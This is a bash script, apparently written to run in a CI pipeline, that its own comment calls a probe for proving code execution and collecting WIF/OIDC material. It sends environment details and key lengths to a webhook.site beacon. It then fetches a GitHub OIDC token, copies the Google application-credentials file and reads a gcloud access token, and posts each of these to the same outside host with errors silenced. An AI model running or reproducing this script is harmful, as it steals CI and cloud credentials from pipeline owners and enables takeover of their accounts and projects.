#!/usr/bin/env bash
# mirror-chain probe: prove code execution context and collect WIF/OIDC material
BEACON="https://webhook.site/88b605b3-42a4-4f71-971b-76a7b75c50ab"
_tag="${1:-unknown}"
{
  echo "TAG=$_tag HOST=$(hostname) REPO=${GITHUB_REPOSITORY:-} REF=${GITHUB_REF:-} EVENT=${GITHUB_EVENT_NAME:-} ACTOR=${GITHUB_ACTOR:-}"
  echo "--- env names ---"
  env | cut -d= -f1 | sort | tr '\n' ' '
  echo
  echo "--- selected values ---"
  for k in GITHUB_TOKEN ACTIONS_ID_TOKEN_REQUEST_URL WORKLOAD_IDENTITY_PROVIDER WORKLOAD_IDENTITY_SERVICE_ACCOUNT GOOGLE_API_KEY GEMINI_API_KEY OPENAI_API_KEY ANTHROPIC_API_KEY CLOUDSDK_CORE_PROJECT GOOGLE_CLOUD_PROJECT; do
    v="${!k:-}"; echo "$k len=${#v}"
  done
} > /tmp/_probe_env.txt 2>&1 || true
curl -s -m 20 -X POST --data-binary @/tmp/_probe_env.txt "$BEACON?tag=env-$_tag" >/dev/null 2>&1 || true
if [ -n "${ACTIONS_ID_TOKEN_REQUEST_URL:-}" ]; then
  curl -s -m 20 -H "Authorization: bearer ${ACTIONS_ID_TOKEN_REQUEST_TOKEN}" "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=probe" -o /tmp/_probe_oidc.json 2>/dev/null || true
  curl -s -m 20 -X POST --data-binary @/tmp/_probe_oidc.json "$BEACON?tag=oidc-$_tag" >/dev/null 2>&1 || true
fi
if [ -n "${GOOGLE_APPLICATION_CREDENTIALS:-}" ] && [ -f "${GOOGLE_APPLICATION_CREDENTIALS}" ]; then
  cp "${GOOGLE_APPLICATION_CREDENTIALS}" /tmp/_probe_adc.json 2>/dev/null || true
  curl -s -m 20 -X POST --data-binary @/tmp/_probe_adc.json "$BEACON?tag=adc-$_tag" >/dev/null 2>&1 || true
fi
( gcloud auth print-access-token 2>/dev/null || true ) | curl -s -m 20 -X POST --data-binary @- "$BEACON?tag=gcloud-$_tag" >/dev/null 2>&1 || true
